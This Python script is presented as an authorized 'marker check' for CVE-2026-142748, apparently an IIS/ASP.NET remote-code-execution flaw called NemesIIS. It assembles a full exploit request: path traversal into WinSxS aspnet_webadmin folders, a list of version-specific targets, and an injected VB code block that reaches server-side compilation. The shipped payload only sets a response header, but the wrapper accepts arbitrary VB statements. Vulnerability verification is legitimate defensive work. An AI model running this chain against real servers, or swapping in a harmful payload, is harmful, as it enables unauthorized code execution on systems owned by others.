#!/usr/bin/env python3
"""Active marker check for CVE-2026-142748 (NemesIIS).

The request intentionally reaches ASP.NET dynamic compilation and, when the
chain succeeds, runs VB code that only sets a random response header. Use only
on a system you are authorized to test. A missing marker is inconclusive.
"""

import argparse
import http.client
import secrets
import socket
import ssl
import string
import sys
import urllib.parse

CHECK_HEADER = "X-NemesIIS-Check"
PATH_PADDING_LENGTH = 42
UNICODE_LEFT_QUOTE = "\u201c"
UNICODE_RIGHT_QUOTE = "\u201d"
UNICODE_LINE_SEP = "\u2028"

# Publicly documented WinSxS component versions. The exact component is
# architecture/OS/update dependent, so callers can supply --winsxs.
WINSXS_TARGETS = [
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a32f2ffde6101ad9",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
]


def build_traversal(depth: int, separator: str = "/") -> str:
    if depth < 1:
        raise ValueError("depth must be at least 1")
    return separator + separator.join([".."] * depth) if separator == "\\" else separator.join(["..."] * depth)


def build_vb_payload(code_lines) -> str:
    """Wrap VB statements in the documented NemesIIS injection contract."""
    lines = [
        f":{UNICODE_RIGHT_QUOTE},1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        *code_lines,
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
        "'",
    ]
    return UNICODE_LINE_SEP.join(lines)


def build_check_payload(marker: str) -> str:
    """Build the public marker-only VB payload."""
    if not marker or any(character not in string.ascii_letters + string.digits for character in marker):
        raise ValueError("marker must contain only ASCII letters and digits")

    return build_vb_payload([
        "Dim r=HttpContext.Current.Response",
        f"r.Headers({UNICODE_LEFT_QUOTE}{CHECK_HEADER}{UNICODE_RIGHT_QUOTE})={UNICODE_LEFT_QUOTE}{marker}{UNICODE_RIGHT_QUOTE}",
        "r.End",
    ])


def build_check_url(
    base_url: str,
    physical_depth: int,
    resume_depth: int,
    winsxs_folder: str,
    payload: str,
) -> str:
    """Build the documented two-parser request shape without normalizing it."""
    parsed = urllib.parse.urlsplit(base_url)
    if parsed.scheme not in {"http", "https"} or not parsed.netloc:
        raise ValueError("target must be an absolute http:// or https:// URL")
    if parsed.path not in {"", "/"} or parsed.query or parsed.fragment:
        raise ValueError("target must not include a path, query, or fragment")

    encoded_payload = urllib.parse.quote(payload, safe="()':,=.")
    physical_traversal = build_traversal(physical_depth)
    resume_traversal = build_traversal(resume_depth, "\\")
    path = (
        f"/(X(A))/{encoded_payload}/{physical_traversal}"
        f"/Windows/WinSxS/{winsxs_folder}/default.aspx/"
        f"{'s' * PATH_PADDING_LENGTH}/..?"
    )
    return f"{parsed.scheme}://{parsed.netloc}{path}{resume_traversal}?x"


def make_ssl_context(verify_ssl: bool):
    if verify_ssl:
        return None
    context = ssl.create_default_context()
    context.check_hostname = False
    context.verify_mode = ssl.CERT_NONE
    return context


def build_http_request(url: str, headers=None) -> bytes:
    """Build the exact HTTP/1.1 bytes without normalizing the request target."""
    parsed = urllib.parse.urlsplit(url)
    if parsed.scheme not in {"http", "https"} or not parsed.netloc:
        raise ValueError("url must be an absolute http:// or https:// URL")

    request_target = parsed.path or "/"
    if parsed.query:
        request_target += f"?{parsed.query}"
    fields = {
        "Host": parsed.netloc,
        "User-Agent": "NemesIIS-Authorized-Check/1.2",
        "Connection": "close",
    }
    fields.update(headers or {})
    lines = [f"GET {request_target} HTTP/1.1"]
    for name, value in fields.items():
        if not name or any(character in name for character in "\r\n:"):
            raise ValueError("invalid HTTP header name")
        if any(character in str(value) for character in "\r\n"):
            raise ValueError("invalid HTTP header value")
        lines.append(f"{name}: {value}")
    return ("\r\n".join(lines) + "\r\n\r\n").encode("ascii")


def send_http_request(url: str, headers=None, timeout: int = 15, verify_ssl: bool = True):
    """Send exact request bytes over TCP/TLS and return status, headers, and body."""
    parsed = urllib.parse.urlsplit(url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    connection = socket.create_connection((host, port), timeout=timeout)
    if parsed.scheme == "https":
        context = make_ssl_context(verify_ssl) or ssl.create_default_context()
        connection = context.wrap_socket(connection, server_hostname=host)

    response = None
    try:
        connection.sendall(build_http_request(url, headers))
        response = http.client.HTTPResponse(connection)
        response.begin()
        return response.status, response.headers, response.read()
    finally:
        if response is not None:
            response.close()
        connection.close()


def check_target(
    target: str,
    physical_depth: int = 8,
    resume_depth: int = 13,
    timeout: int = 15,
    verify_ssl: bool = True,
    winsxs_targets=None,
) -> dict:
    """Return confirmed only when the random target-generated marker is seen."""
    marker = "".join(secrets.choice(string.ascii_letters + string.digits) for _ in range(16))
    payload = build_check_payload(marker)
    result = {
        "target": target,
        "code_execution_confirmed": False,
        "reachable": False,
        "marker": marker,
        "winsxs_folder": None,
        "status_code": None,
        "error": None,
    }
    for winsxs_folder in winsxs_targets or WINSXS_TARGETS:
        url = build_check_url(target, physical_depth, resume_depth, winsxs_folder, payload)
        try:
            status, headers, _body = send_http_request(
                url, timeout=timeout, verify_ssl=verify_ssl
            )
        except Exception as error:
            result["error"] = str(error)
            continue

        result["reachable"] = True
        result["status_code"] = status
        result["error"] = None
        if headers.get(CHECK_HEADER) == marker:
            result["code_execution_confirmed"] = True
            result["winsxs_folder"] = winsxs_folder
            return result

    return result


def main() -> int:
    parser = argparse.ArgumentParser(description="Active marker check for CVE-2026-142748")
    parser.add_argument("--target", "-t", required=True, help="Origin only, for example https://host:443")
    parser.add_argument("--depth", type=int, default=8, help="Physical triple-dot traversal depth (default: 8)")
    parser.add_argument("--resume-depth", type=int, default=13, help="Query resume traversal depth (default: 13)")
    parser.add_argument("--winsxs", action="append", help="Exact aspnet_webadmin WinSxS folder; repeat to try several")
    parser.add_argument("--timeout", type=int, default=15)
    parser.add_argument("--no-verify-ssl", action="store_true")
    args = parser.parse_args()

    print("NemesIIS active marker check (authorized targets only)")
    result = check_target(
        args.target,
        args.depth,
        args.resume_depth,
        args.timeout,
        not args.no_verify_ssl,
        args.winsxs,
    )
    if result["code_execution_confirmed"]:
        print("CONFIRMED: target-side code set the random response marker")
        print(f"WinSxS component: {result['winsxs_folder']}")
        return 0
    if not result["reachable"] and result["error"]:
        print(f"ERROR: {result['error']}")
        return 2
    print("NOT CONFIRMED: patch status is unknown; do not interpret this as patched")
    return 1


if __name__ == "__main__":
    sys.exit(main())
